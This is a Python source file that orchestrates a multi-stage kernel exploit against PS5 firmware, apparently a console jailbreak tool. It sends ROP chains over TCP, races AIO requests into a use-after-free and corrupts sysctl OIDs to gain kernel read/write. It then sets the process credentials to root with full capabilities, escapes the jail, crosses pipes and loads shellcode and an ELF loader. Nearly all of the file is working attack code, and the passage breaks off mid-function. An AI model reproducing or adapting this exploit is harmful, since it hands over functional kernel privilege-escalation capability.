"""Relapse kernel exploit orchestrator.

Drives the multi-stage relapse exploit over a TCP back-channel.
Stage ROP chain builders are in relapse_stages.py (RelapseStageMixin).

Flow:
  1. Park AIO workers, claim pending requests
  2. Race: churn + UAF + churn + spray → arm OID A, steer, arm OID B
  3. Slow R/W via sysctl window + OID C high-writer
  4. Allproc walk → find proc → escalate privileges
  5. kexp.py: load elfldr via JIT shm, call entry → bootstrap.elf
  6. Cleanup: cancel AIO, close fds, exit thread
"""
import hashlib
import os
import struct
import time

from chains.relapse_offsets import RELAPSE_OFFSETS, RELAPSE_TUNE, RELAPSE_TUNE_OVERRIDES
from chains.relapse_stages import RelapseStageMixin
from rop import (
    JB_ATTR,
    N_OFF_CONN_FD,
    PROC_P_DYNLIB,
    PROC_P_FD,
    PROC_P_PID,
    PROC_P_UCRED,
    UCRED_CR_NGROUPS,
    UCRED_CR_PRISON,
    UCRED_CR_RGID,
    UCRED_CR_RUID,
    UCRED_CR_SCECAPS0,
    UCRED_CR_SCECAPS1,
    UCRED_CR_SVGID,
    UCRED_CR_SVUID,
    UCRED_CR_UID,
    Rop,
    wrap,
)

POST_RETURN_REPAIR_SHA256 = '7399f735f4ccb13e87c42ed2bb226262232b06111f27466269c1abd110ec3045'
POST_RETURN_REPAIR_OFFSET = 0x2000

# Largest wrapped stage is currently 0x5F50; 0x7000 keeps headroom while
# fitting inside the 0xC000 gap between relocated CHAIN_A and CHAIN_B.
_RELOAD_SIZE = 0x7000


def _pack_post_return_repair_args(read_ptr, write_ptr, fds,
                                  segment_addr_field, original_addr,
                                  segment_size_field, original_size):
    """Flat argument block for the crossed-pipe repair function."""
    if len(fds) != 4:
        raise ValueError('need master and victim read/write fds')
    return struct.pack('<QQ4i4QiI2Q', read_ptr, write_ptr, *fds,
                       segment_addr_field, original_addr,
                       segment_size_field, original_size,
                       -1, 0, 0, 0)


def _segment_valid_for_kstuff(addr, size):
    """Match kstuff-ng's SceShellCore text-segment bounds check."""
    return (0x10000 <= addr < 0x800000000000
            and 6 <= size < 0x800000000000 - addr)


def _recv_exact(conn, n, timeout=45):
    import socket as _sock
    conn.settimeout(timeout)
    buf = b''
    while len(buf) < n:
        chunk = conn.recv(n - len(buf))
        if not chunk:
            break
        buf += chunk
        try:
            conn.setsockopt(_sock.IPPROTO_TCP, 12, 1)  # TCP_QUICKACK
        except OSError:
            pass
    return buf


def _u32(data, off=0):
    return struct.unpack_from('<I', data, off)[0]


def _u64(data, off=0):
    return struct.unpack_from('<Q', data, off)[0]



class RelapseOrchestrator(RelapseStageMixin):
    """Drives the multi-stage relapse exploit over TCP."""

    def __init__(self, conn, N, LC, LK_base, kernel_base, fw, ko,
                 spray_mode=None, buf_data_off=None):
        self.conn = conn
        self.N = N
        self.LC = LC
        self.LK = LK_base
        self.kbase = kernel_base
        self.fw = fw
        self.ko = ko

        ro = RELAPSE_OFFSETS.get(fw.version)
        if ro is None:
            raise ValueError(f'No relapse offsets for firmware {fw.version}')
        self.ro = ro
        self.tune = dict(RELAPSE_TUNE)
        self.tune.update(RELAPSE_TUNE_OVERRIDES.get(fw.version, {}))
        if spray_mode is not None:
            self.tune['spray_mode'] = spray_mode
        required = (ro['oid_original_kind'] >> 24) - (ro['oid_writable_kind'] >> 24)
        min_waiters = required + 2
        self.tune['waiters'] = max(self.tune['waiters'], min_waiters)
        if required > 1 and self.tune['spray_mode'] == 'aio' and spray_mode is None:
            self.tune['spray_mode'] = 'sendmsg'
        self.spray_fd = None

        buf_off = buf_data_off if buf_data_off is not None else self.fw.sn['buf_recv']
        self.BUF = N + buf_off
        self.CONN_FD_LOC = self.N + N_OFF_CONN_FD
        self.SCRATCH = self.BUF + 0x2000
        self.CHAIN_A = N + buf_off + 0x7E90
        self.CHAIN_B = N + buf_off + 0x41E90
        self._next_dest = 'B'

    def kaddr(self, rva):
        return self.kbase + rva

    def _cur_dest(self):
        return self.CHAIN_B if self._next_dest == 'B' else self.CHAIN_A

    def _other_dest(self):
        return self.CHAIN_A if self._next_dest == 'B' else self.CHAIN_B

    RELOAD_SIZE = _RELOAD_SIZE

    def _send_chain(self, chain_bytes, read_marker=None):
        dest = self._cur_dest()
        payload = wrap(chain_bytes, dest)
        if len(payload) > self.RELOAD_SIZE:
            raise ValueError(f'chain too large: {len(payload):#x} > {self.RELOAD_SIZE:#x}')
        payload = payload.ljust(self.RELOAD_SIZE, b'\x00')
        import socket as _sock
        try:
            self.conn.setsockopt(_sock.IPPROTO_TCP, _sock.TCP_NODELAY, 1)
        except OSError:
            pass
        if self.diag:
            print(f'[relapse] SEND {len(chain_bytes)}B -> {dest:#x} (fd_slot={self.CONN_FD_LOC:#x})')
        self.conn.sendall(payload)
        self._next_dest = 'A' if self._next_dest == 'B' else 'B'
        do_read = read_marker if read_marker is not None else self.diag
        if do_read:
            tag = _recv_exact(self.conn, 8, timeout=4)
            if len(tag) == 8:
                print(f'[PS5] stage marker {tag!r}')
            else:
                print(f'[PS5] NO stage marker ({len(tag)}B) — chain did not reach entry')

    def _new_rop(self, base_off=0x50):
        dest = self._cur_dest()
        return Rop(self.N, self.LC, self.LK, dest + base_off, fw=self.fw,
                   conn_fd_loc=self.CONN_FD_LOC)

    def _reload_dest(self):
        return self._other_dest()

    def _park_current_chain(self):
        r = self._new_rop()
        if self.diag:
            r.notif_tcp_later(b'S:PARK! ')
        r.halt()
        self._send_chain(r.build(auto_ending=False))

    def _abort_relocation(self, reason):
        """Park the hijacked thread in the original chain if mmap fails."""
        try:
            self.conn.sendall(struct.pack('<Q', self.CHAIN_A))
            self._park_current_chain()
        except OSError:
            # A closed connection leaves no safe way to supply a new chain.
            pass
        raise RuntimeError(reason)

    def _relocate_workarea(self):
        """Move Relapse's ROP work area out of libSceNet's managed pool."""
        if self._next_dest != 'B':
            raise RuntimeError('work-area relocation must be the first stage')

        size = 0x20000
        self._send_chain(self.stage_relocate_workarea(size))
        if self.diag:
            cp = _recv_exact(self.conn, 8, timeout=4)
            print(f'[PS5] checkpoint {cp!r}')
        reply = _recv_exact(self.conn, 8)
        if len(reply) != 8:
            self._abort_relocation(f'work-area mmap returned {len(reply)} bytes')

        base = _u64(reply)
        valid = (0x10000 <= base < (1 << 47) - size
                 and base % 0x4000 == 0)
        if not valid:
            self._abort_relocation(f'work-area mmap failed/invalid: {base:#x}')
        if self.diag:
            cp = _recv_exact(self.conn, 8, timeout=4)
            print(f'[PS5] checkpoint {cp!r}')
        selected = base + 0x4000
        self.conn.sendall(struct.pack('<Q', selected))
        if self.diag:
            for _ in range(3):
                cp = _recv_exact(self.conn, 8, timeout=4)
                print(f'[PS5] checkpoint {cp!r}')

        self.SCRATCH = base + 0x1000
        self.CHAIN_A = selected
        self.CHAIN_B = base + 0x10000
        print(f'[relapse] Work area mapped at {base:#x}: '
              f'scratch={self.SCRATCH:#x} '
              f'chain_a={self.CHAIN_A:#x} chain_b={self.CHAIN_B:#x}')

        if self.diag:
            self._diag_net_state()

        # The first relocated chain still uses the original fd slot, then
        # copies that 8-byte value into the private mapping for later stages.
        new_fd_loc = base + 0x3000
        self._send_chain(self.stage_copy_conn_fd(new_fd_loc))
        ack = _recv_exact(self.conn, 8)
        if len(ack) != 8 or not (2 < _u64(ack) < 0x100000):
            try:
                self._park_current_chain()
            except OSError:
                pass
            raise RuntimeError(f'copied TCP fd invalid: {ack.hex()}')
        self.CONN_FD_LOC = new_fd_loc
        print(f'[relapse] TCP fd copied to {new_fd_loc:#x} '
              f'(fd={_u64(ack)})')

    def _diag_net_state(self):
        """Live libSceNet memory dump over TCP for diagnostics."""
        sn = self.fw.sn
        N = self.N
        regions = [
            ('conn_fd_safe', N + N_OFF_CONN_FD,       0x10),
            ('conn_fd_pool', self.BUF + 0x1000, 0x10),
            ('buf_hdr',      N + sn['buf_hdr'],       0x40),
            ('data_start',   N + sn['data_start'],    0x20),
            ('timer_mgr',    N + sn['timer_mgr'],     0x40),
            ('tmr+0x3A0',    N + sn['timer_mgr'] + 0x3A0, 0x40),
            ('session_head', N + sn['session_head'],  0x40),
            ('got_memset',   N + sn['got_memset'],    0x20),
            ('payload_hdr',  self.BUF + 0x40000, 0x40),
            ('bss_50000',    N + 0x50000,             0x40),
        ]
        r = self._new_rop()
        r.notif_tcp_later(b'DIAG    ')
        r.align()
        marker = r.notif_slot()
        for name, addr, size in regions:
            r.tcp_send_addr(addr, size)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        msg = r.place(b'RELAPSE DIAG\x00')
        r.set(marker, r.addr(msg))
        print('[relapse] Stage: diag_net_state (TCP dump)')
        self._send_chain(r.build(auto_ending=False), read_marker=False)
        cp = _recv_exact(self.conn, 8, timeout=4)
        print(f'[PS5] checkpoint {cp!r}')
        tag = _recv_exact(self.conn, 8, timeout=4)
        print(f'[PS5] stage marker {tag!r}')
        for name, addr, size in regions:
            b = _recv_exact(self.conn, size, timeout=5)
            if len(b) != size:
                print(f'[diag] {name} short read ({len(b)}B)')
                break
            words = ' '.join(f'{_u64(b, i):016x}' for i in range(0, size, 8))
            print(f'[diag] {name:<13} @{addr:#x}: {words}')

    # ═══════════════════════════════════════════════════════════════
    # Orchestrator
    # ═══════════════════════════════════════════════════════════════

    def run(self, diag=False, smoketest=False):
        """Run the relapse exploit. Returns (success, msg).
        Does NOT send a finalization chain — the caller handles that."""
        self.diag = diag
        print(f'\n{"="*64}')
        print('  RELAPSE: AIO multi-wait mode-0 UAF → kernel R/W')
        print(f'  FW {self.fw.version} | kbase=0x{self.kbase:x}')
        if diag:
            print('  DIAG MODE: TCP checkpoint markers enabled')
        print(f'{"="*64}\n')

        try:
            self._relocate_workarea()
            if smoketest:
                return self._run_diag()
            return self._run_exploit()
        except (OSError, struct.error, ValueError, TimeoutError) as e:
            import traceback
            print(f'\n[-] Exploit error: {e}')
            traceback.print_exc()
            return False, 'CLEANUP'

    def _run_exploit(self):
        conn = self.conn
        ro = self.ro
        t = self.tune
        _t0 = time.time()
        def _phase(name):
            nonlocal _t0
            now = time.time()
            print(f'  [{now - _t0:.2f}s] {name}')
            _t0 = now

        # ── Load payload files ──
        base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        payload_path = os.path.join(base_dir, 'external/elfldr-ps5.elf')
        with open(payload_path, 'rb') as f:
            elfldr_bin = f.read()
        with open(os.path.join(base_dir, 'external/post_esc_nkexp.bin'), 'rb') as f:
            post_esc_bin = f.read()
        with open(os.path.join(base_dir, 'external/post_return_repair.bin'), 'rb') as f:
            repair_bin = f.read()
        if hashlib.sha256(repair_bin).hexdigest() != POST_RETURN_REPAIR_SHA256:
            raise RuntimeError('post-return repair shellcode checksum changed')
        sc_min_pages = max(0x4000, (len(post_esc_bin) + POST_RETURN_REPAIR_OFFSET + 0xFFF) & ~0xFFF)
        if len(post_esc_bin) >= POST_RETURN_REPAIR_OFFSET or \
                POST_RETURN_REPAIR_OFFSET + len(repair_bin) > sc_min_pages:
            raise RuntimeError('repair shellcode overlaps post_esc or JIT mapping')

        # ── Park AIO workers ──
        aio_fds = []
        n_workers = 2
        chain = self.stage_park_workers(0, n_per_batch=n_workers)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        park_pair = _recv_exact(conn, 8)
        aio_fds.extend([_u32(park_pair, 0), _u32(park_pair, 4)])
        print(f'  Workers parked ({n_workers})')
        _phase('park_workers')

        # ── Setup AIO requests ──
        waiter_count = t['waiters']
        setup_batches = (waiter_count + 3) // 4
        all_ids = []
        for bi in range(setup_batches):
            n_per_batch = min(4, waiter_count - bi * 4)
            chain = self.stage_setup_batch(bi, n_per_batch=n_per_batch)
            self._send_chain(chain)
            hdr = _recv_exact(conn, 4)
            n = _u32(hdr)
            ids_data = _recv_exact(conn, n * 4)
            states_data = _recv_exact(conn, n * 4)
            pairs_data = _recv_exact(conn, n * 8)
            for i in range(n):
                state = _u32(states_data, i * 4) & 0xFFFF
                if state in (1, 2):
                    all_ids.append(_u32(ids_data, i * 4))
                aio_fds.extend([_u32(pairs_data, i * 8), _u32(pairs_data, i * 8 + 4)])
            print(f'  batch #{bi}: {len(all_ids)} pending')
            if self.diag:
                print(f'  [diag] ids={ids_data.hex()} states={states_data.hex()} pairs={pairs_data.hex()}')

        _phase('setup_batches')

        if len(all_ids) < waiter_count:
            return False, 'SETUP FAIL'

        group_count = min(len(all_ids), waiter_count)
        group_ids = bytearray(group_count * 4)
        for i in range(group_count):
            struct.pack_into('<I', group_ids, i * 4, all_ids[i])

        # ── Setup sendmsg spray (if needed) ──
        if self.tune['spray_mode'] == 'sendmsg':
            self.tune['requests'] = min(group_count, 17)
            chain = self.stage_pin_cpu()
            self._send_chain(chain)
            _phase('pin_cpu')
            self.spray_fd = 0
            print(f'  Sendmsg spray: fd={self.spray_fd} (intentional EBADF)')
            _phase('spray_socket')

        # ── Arm OID A ──
        success = self._arm_oid(
            'arm_a', bytes(group_ids), group_count,
            ro['oid_a']['deadSink'], ro['oid_a']['kindByte3'],
            'kern.smp.cpus')
        if not success:
            return False, 'ARM A FAIL'
        print('[+] OID A armed (kern.smp.cpus writable)')
        _phase('arm_a')

        # ── Steer OID A ──
        print('\n[*] Steering OID A window...')
        steer_ids, steer_count = self._claim_fresh_group(aio_fds)
        steer_ok = self._steer_window(
            bytes(struct.pack('<' + 'I' * steer_count, *steer_ids)),
            steer_count)
        if not steer_ok:
            return False, 'STEER FAIL'
        print('[+] OID A steered → writes to OID B arg1')
        _phase('steer')

        # ── Arm OID B ──
        print('\n[*] Arming OID B (kern.smp.maxcpus)...')
        arm_b_ids, arm_b_count = self._claim_fresh_group(aio_fds)
        success_b = self._arm_oid(
            'arm_b', struct.pack('<' + 'I' * arm_b_count, *arm_b_ids),
            arm_b_count,
            ro['oid_a']['deadSink'], ro['oid_b']['kindByte3'],
            'kern.smp.maxcpus')
        if not success_b:
            return False, 'ARM B FAIL'
        print('[+] OID B armed (kern.smp.maxcpus writable)')
        _phase('arm_b')

        if self.tune['spray_mode'] == 'sendmsg':
            chain = self.stage_unpin_cpu()
            self._send_chain(chain)
            _phase('unpin_cpu')

        # Collect AIO IDs + fds for cleanup AFTER all kernel R/W is done.
        # Can't clean up now — AIO requests occupy the sysctl OID memory (UAF spray).
        # Deleting them frees the memory and breaks kernel R/W.
        cleanup_ids = list(all_ids)
        cleanup_ids.extend(steer_ids[:steer_count])
        cleanup_ids.extend(arm_b_ids[:arm_b_count])
        valid_aio_fds = sorted({fd for fd in aio_fds if 0 < fd < 0x10000})

        # ── Prepare OID C (high-writer) ──
        oid_c_kind_addr = self.kbase + ro['oid_c']['kind']
        oid_c_arg1_addr = self.kbase + ro['oid_c']['arg1']
        oid_b_arg1_hi_addr = self.kbase + ro['oid_b']['arg1'] + 4

        print('\n[*] Preparing OID C (high-writer)...')
        chain = self.stage_kwrite32_batch([
            (oid_c_kind_addr, ro['oid_writable_kind']),
            (oid_c_arg1_addr, oid_b_arg1_hi_addr & 0xFFFFFFFF),
            (oid_c_arg1_addr + 4, (oid_b_arg1_hi_addr >> 32) & 0xFFFFFFFF),
        ])
        self._send_chain(chain); _recv_exact(conn, 1)
        print(f'  OID C → 0x{oid_b_arg1_hi_addr:x}')
        _phase('oid_c_prep')

        # ── Helpers using OID C for unrestricted range switching ──
        window_high = [0xFFFFFFFF]

        def set_window_high(hi):
            if hi == window_high[0]:
                return
            chain = self.stage_kwrite32_oidc(hi)
            self._send_chain(chain)
            _recv_exact(conn, 1)
            window_high[0] = hi

        def kwrite32(addr, val):
            set_window_high((addr >> 32) & 0xFFFFFFFF)
            chain = self.stage_kwrite32(addr, val)
            self._send_chain(chain)
            _recv_exact(conn, 1)

        def kread32_batch(addrs):
            set_window_high((addrs[0] >> 32) & 0xFFFFFFFF)
            chain = self.stage_kread_batch(addrs)
            self._send_chain(chain)
            data = _recv_exact(conn, len(addrs) * 8)
            return [_u32(data, i * 8) for i in range(len(addrs))]

        def kread64(addr):
            vals = kread32_batch([addr, addr + 4])
            return vals[0] | (vals[1] << 32)

        def kread64_batch(addrs):
            flat = []
            for a in addrs:
                flat.extend([a, a + 4])
            vals = kread32_batch(flat)
            return [vals[i*2] | (vals[i*2+1] << 32) for i in range(len(addrs))]

        # Expose kernel R/W as methods for kexp.py
        self.kwrite32 = kwrite32
        self.kread32_batch = kread32_batch
        self.kread64 = kread64
        self.kread64_batch = kread64_batch

        # ── Save OID values + read kernel globals in one batch ──
        oid_c_arg1_addr = self.kbase + ro['oid_c']['arg1']
        allproc_sym = self.kbase + self.ko['allproc']
        # Save oid_a arg2 (deadSink target) — the race may decrement it
        # on "miss" hits, so we restore the original value afterwards.
        oid_a_arg2 = self.kbase + ro['oid_a']['deadSink']
        bulk = kread32_batch([
            self.kbase + ro['oid_a']['arg1'],      # [0]
            self.kbase + ro['oid_a']['arg1'] + 4,   # [1]
            self.kbase + ro['oid_b']['arg1'],        # [2]
            self.kbase + ro['oid_b']['arg1'] + 4,    # [3]
            oid_c_arg1_addr,                         # [4]
            oid_c_arg1_addr + 4,                     # [5]
            allproc_sym, allproc_sym + 4,            # [6,7]
            oid_a_arg2, oid_a_arg2 + 4,              # [8,9]
        ])
        saved_oid_a_arg1 = [bulk[0], bulk[1]]
        saved_oid_b_arg1 = [bulk[2], bulk[3]]
        saved_oid_c_arg1 = [bulk[4], bulk[5]]
        allproc_head = bulk[6] | (bulk[7] << 32)
        saved_oid_a_arg2 = [bulk[8], bulk[9]]
        _phase('oid_saves+globals')
        print(f'  allproc: 0x{allproc_head:x}')

        # ── Find our process ──
        print('[*] Finding SceShellCore process...')
        r_gp = self._new_rop()
        if self.diag:
            r_gp.notif_tcp_later(b'S:GETPID')
        r_gp.align()
        r_gp.call_lk('getpid')
        r_gp.pop_rdi(self.SCRATCH + 0x1F00); r_gp.store()
        bs = r_gp.tcp_send(8)
        r_gp.set(bs, self.SCRATCH + 0x1F00)
        r_gp.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                          conn_fd_loc=self.CONN_FD_LOC)
        self._send_chain(r_gp.build(auto_ending=False))
        pid_data = _recv_exact(conn, 8)
        our_pid = _u32(pid_data, 0)
        print(f'  PID: {our_pid}')

        proc = allproc_head
        found_proc = None
        for hop in range(200):
            vals = kread32_batch([
                proc + PROC_P_PID,
                proc, proc + 4,
            ])
            if vals[0] == our_pid:
                found_proc = proc
                break
            next_proc = vals[1] | (vals[2] << 32)
            if next_proc == 0 or next_proc == allproc_head:
                break
            proc = next_proc

        if not found_proc:
            return False, 'PROC NOT FOUND'
        print(f'[+] Found proc at 0x{found_proc:x} ({hop+1} hops)')

        fields = kread64_batch([
            found_proc + PROC_P_UCRED,
            found_proc + PROC_P_FD,
            found_proc + PROC_P_DYNLIB,
        ])
        ucred, fd_ptr, dynlib = fields[0], fields[1], fields[2]
        rootvnode = kread64(fd_ptr + ro['filedesc']['rdir'])
        _phase('allproc_walk')
        print(f'  ucred=0x{ucred:x} fd=0x{fd_ptr:x}')
        print(f'  rootvnode=0x{rootvnode:x}')

        # ── Escalate privileges (batched writes) ──
        print('\n[*] Escalating privileges...')

        def kwrite32_batch(writes):
            """Batch multiple kwrite32 into one chain. All addrs must share high 32 bits."""
            set_window_high((writes[0][0] >> 32) & 0xFFFFFFFF)
            chain = self.stage_kwrite32_batch(writes)
            self._send_chain(chain)
            _recv_exact(conn, 1)

        # Read ucred fields (save originals for restore after kexp)
        ucred_reads = kread32_batch([
            ucred + UCRED_CR_UID,
            ucred + UCRED_CR_RUID,
            ucred + UCRED_CR_SVUID,
            ucred + UCRED_CR_NGROUPS,
            ucred + UCRED_CR_RGID,
            ucred + UCRED_CR_SVGID,
            ucred + UCRED_CR_SCECAPS0, ucred + UCRED_CR_SCECAPS0 + 4,
            ucred + UCRED_CR_SCECAPS1, ucred + UCRED_CR_SCECAPS1 + 4,
            ucred + UCRED_CR_PRISON, ucred + UCRED_CR_PRISON + 4,
            ucred + 0x80])
        prison0 = ucred_reads[10] | (ucred_reads[11] << 32)
        new_attrs = (ucred_reads[12] & 0x00FFFFFF) | (JB_ATTR << 24)
        dynlib_eboot = kread64(dynlib + ro['dynlib']['eboot'])
        eboot_segs = kread64(dynlib_eboot + ro['dynlib']['segments'])
        dl = ro['dynlib']
        orig_seg_addr, orig_seg_size = kread64_batch([
            eboot_segs + dl['seg_addr'], eboot_segs + dl['seg_size'],
        ])
        print(f'  ShellCore original segment0: '
              f'addr=0x{orig_seg_addr:x} size=0x{orig_seg_size:x}')
        if not _segment_valid_for_kstuff(orig_seg_addr, orig_seg_size):
            print('[!] ShellCore segment0 is already invalid for kstuff; '
                  'reboot PS5 before another attempt.')
            return False, 'INVALID STOCK SHELLCORE SEGMENT'

        # Batch 1: all ucred writes (UIDs + prison + caps + attrs)
        ucred_writes = [
            (ucred + UCRED_CR_UID, 0),
            (ucred + UCRED_CR_RUID, 0),
            (ucred + UCRED_CR_SVUID, 0),
            (ucred + UCRED_CR_NGROUPS, 1),
            (ucred + UCRED_CR_RGID, 0),
            (ucred + UCRED_CR_SVGID, 0),
            (ucred + UCRED_CR_SCECAPS0, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS0 + 4, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS1, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS1 + 4, 0xFFFFFFFF),
            (ucred + 0x80, new_attrs),
        ]
        if prison0 is not None:
            ucred_writes.append((ucred + UCRED_CR_PRISON, prison0 & 0xFFFFFFFF))
            ucred_writes.append((ucred + UCRED_CR_PRISON + 4, (prison0 >> 32) & 0xFFFFFFFF))
        kwrite32_batch(ucred_writes)
        print('  UIDs + prison + caps + attrs')

        # Batch 3: filesystem roots
        fd_writes = [
            (fd_ptr + ro['filedesc']['cdir'], rootvnode & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['cdir'] + 4, (rootvnode >> 32) & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['rdir'], rootvnode & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['rdir'] + 4, (rootvnode >> 32) & 0xFFFFFFFF),
            (fd_ptr + ro['filedesc']['jdir'], 0),
            (fd_ptr + ro['filedesc']['jdir'] + 4, 0),
        ]
        kwrite32_batch(fd_writes)
        print('  Filesystem roots set')

        # Batch 4: dynlib syscall range + status
        dynlib_writes = [
            (dynlib + dl['syscall_start'], 0),
            (dynlib + dl['syscall_start'] + 4, 0),
            (dynlib + dl['syscall_end'], 0xFFFFFFFF),
            (dynlib + dl['syscall_end'] + 4, 0xFFFFFFFF),
            (dynlib + dl['status'], 0),
        ]
        kwrite32_batch(dynlib_writes)

        # Batch 5: eboot segments
        seg_writes = [
            (eboot_segs + dl['seg_addr'], 0),
            (eboot_segs + dl['seg_addr'] + 4, 0),
            (eboot_segs + dl['seg_size'], 0xFFFFFFFF),
            (eboot_segs + dl['seg_size'] + 4, 0xFFFFFFFF),
        ]
        kwrite32_batch(seg_writes)
        print('  Dynlib + eboot patched')
        print('[+] Privilege escalation complete!')
        _phase('priv_esc')

        # ── Create + cross pipes via ROP (sysctl R/W) ──
        PAGE_SIZE = 0x4000
        LK_OFFSETS = self.fw.lk
        FDS = 0x30

        print('\n[*] Creating crossed pipes...')
        # pipe2 ×2 via ROP
        r_pipes = self._new_rop()
        S = self.SCRATCH
        pipe_buf = S + 0x1D00
        r_pipes.align()
        r_pipes.pop_rdi(pipe_buf); r_pipes.pop_rsi(0)
        r_pipes.call_lk('pipe2')
        r_pipes.align()
        r_pipes.pop_rdi(pipe_buf + 8); r_pipes.pop_rsi(0)
        r_pipes.call_lk('pipe2')
        bs = r_pipes.tcp_send(16)
        r_pipes.set(bs, pipe_buf)
        r_pipes.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                             conn_fd_loc=self.CONN_FD_LOC)
        self._send_chain(r_pipes.build(auto_ending=False))
        pipe_data = _recv_exact(conn, 16)
        master_rd = struct.unpack_from('<i', pipe_data, 0)[0]
        master_wr = struct.unpack_from('<i', pipe_data, 4)[0]
        victim_rd = struct.unpack_from('<i', pipe_data, 8)[0]
        victim_wr = struct.unpack_from('<i', pipe_data, 12)[0]
        print(f'  pipes: master=[{master_rd},{master_wr}] victim=[{victim_rd},{victim_wr}]')

        # Read fdt → ofiles
        fdt = kread64(fd_ptr)
        ofiles = fdt + 8
        print(f'  ofiles=0x{ofiles:x}')

        # Cross: master pipe data → victim pipe data
        mfp = kread64(ofiles + master_rd * FDS)
        mfd = kread64(mfp)
        vfp = kread64(ofiles + victim_rd * FDS)
        vfd = kread64(vfp)
        kwrite32(mfd + 0x10, vfd & 0xFFFFFFFF)
        kwrite32(mfd + 0x14, (vfd >> 32) & 0xFFFFFFFF)
        print(f'  crossing: m_fdata=0x{mfd:x} v_fdata=0x{vfd:x}')

        # fhold all 4 pipe fds
        for fd_val in [master_rd, master_wr, victim_rd, victim_wr]:
            fp = kread64(ofiles + fd_val * FDS)
            cnt_vals = kread32_batch([fp + 0x28])
            kwrite32(fp + 0x28, cnt_vals[0] + 1)
        print('  fhold complete')
        _phase('pipe_crossing')

        # ── Restore OIDs via pipe R/W (ROP — no shellcode needed) ──
        pipe_fds = (master_rd, master_wr, victim_rd, victim_wr)
        oid_a_kind = self.kbase + ro['oid_a']['kind']
        oid_a_arg1 = self.kbase + ro['oid_a']['arg1']
        oid_b_kind = self.kbase + ro['oid_b']['kind']
        oid_b_arg1 = self.kbase + ro['oid_b']['arg1']
        cpus_oid = oid_a_kind - 0x1C
        maxcpus_oid = oid_b_kind - 0x1C

        print('[*] Restoring OIDs via pipe R/W...')
        chain = self.stage_pipe_kw32_batch([
            (oid_c_kind_addr, ro['oid_original_kind']),
            (oid_c_arg1_addr, saved_oid_c_arg1[0]),
            (oid_c_arg1_addr + 4, saved_oid_c_arg1[1]),
            (maxcpus_oid + 0x58, 0), (maxcpus_oid + 0x5C, 0),
            (oid_b_kind, ro['oid_original_kind']),
            (oid_b_arg1, saved_oid_b_arg1[0]),
            (oid_b_arg1 + 4, saved_oid_b_arg1[1]),
            (oid_a_arg2, saved_oid_a_arg2[0]),
            (oid_a_arg2 + 4, saved_oid_a_arg2[1]),
            (cpus_oid + 0x58, 0), (cpus_oid + 0x5C, 0),
            (oid_a_kind, ro['oid_original_kind']),
            (oid_a_arg1, saved_oid_a_arg1[0]),
            (oid_a_arg1 + 4, saved_oid_a_arg1[1]),
        ], pipe_fds, verify_addr=oid_a_kind)
        self._send_chain(chain)
        oid_verify = _recv_exact(conn, 8)
        if len(oid_verify) == 8:
            oid_kind_after = _u64(oid_verify)
            expected = ro['oid_original_kind']
            ok = '✓' if (oid_kind_after & 0xFFFFFFFF) == expected else '✗ MISMATCH'
            print(f'  OID A kind after restore: 0x{oid_kind_after:x} '
                  f'(expected 0x{expected:x}) {ok}')
            if (oid_kind_after & 0xFFFFFFFF) != expected:
                return False, 'OID RESTORE VERIFY FAILED'
        else:
            print(f'  OID restore: no verify response ({len(oid_verify)}B)')
            return False, 'OID RESTORE NO RESPONSE'

        # Confirm sysctl R/W is dead — try a write_test, should fail
        print('  Confirming sysctl R/W is dead...')
        try:
            chain = self.stage_write_test('kern.smp.cpus', 0x41414141)
            self._send_chain(chain)
            data = _recv_exact(conn, 12, timeout=5)
            readback = _u32(data, 4) if len(data) >= 8 else 0
            if readback == 0x41414141:
                print('  ✗ sysctl R/W still alive! OID restore failed')
                # Undo the test write
                chain = self.stage_write_test('kern.smp.cpus', _u32(data, 0))
                self._send_chain(chain)
                _recv_exact(conn, 12, timeout=5)
                return False, 'OID RESTORE INCOMPLETE'
            else:
                print(f'  ✓ sysctl write rejected (readback=0x{readback:x})')
        except (OSError, struct.error, TimeoutError):
            print('  ✓ sysctl write failed (expected)')
        _phase('oid_restore')

        # ── Load shellcode + elfldr binaries ──
        print('\n[*] Loading shellcode + binaries...')
        post_esc_entry_off = 0x263

        sc_pages = max(PAGE_SIZE, (len(post_esc_bin) + POST_RETURN_REPAIR_OFFSET + 0xFFF) & ~0xFFF)
        chain = self.stage_jitshm_create(sc_pages)
        self._send_chain(chain)
        sc_fd = struct.unpack_from('<q', _recv_exact(conn, 8), 0)[0]
        if sc_fd < 0:
            return False, 'POST_ESC JITSHM FAIL'
        chain = self.stage_mmap_fd(sc_pages, sc_fd)
        self._send_chain(chain)
        sc_base = _u64(_recv_exact(conn, 8))
        if sc_base == 0 or sc_base == 0xFFFFFFFFFFFFFFFF:
            return False, 'POST_ESC MMAP FAIL'

        chain = self.stage_recv_into(sc_base, (len(post_esc_bin) + 0xF) & ~0xF)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        conn.sendall(post_esc_bin.ljust((len(post_esc_bin) + 0xF) & ~0xF, b'\x00'))
        _recv_exact(conn, 4)

        staging_pages = (len(elfldr_bin) + PAGE_SIZE - 1) & ~(PAGE_SIZE - 1)
        chain = self.stage_mmap_fd(staging_pages, 0xFFFFFFFF, prot=3, flags=0x1002)
        self._send_chain(chain)
        elfldr_staging = _u64(_recv_exact(conn, 8))

        chain = self.stage_recv_into(elfldr_staging, staging_pages)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        conn.sendall(elfldr_bin.ljust(staging_pages, b'\x00'))
        _recv_exact(conn, 4)

        print(f'  sc=0x{sc_base:x} staging=0x{elfldr_staging:x}')
        _phase('load_binaries')

        # ── Pack mega3 args (pipe R/W layout, no sysctl) ──
        ARGS_ADDR = S + 0x0300
        kernel_data_base = self.kbase + self.ko['kdata_delta']

        args = bytearray()
        args += struct.pack('<Q', self.LK + LK_OFFSETS['read'])          # +0x00
        args += struct.pack('<Q', self.LK + LK_OFFSETS['write'])         # +0x08
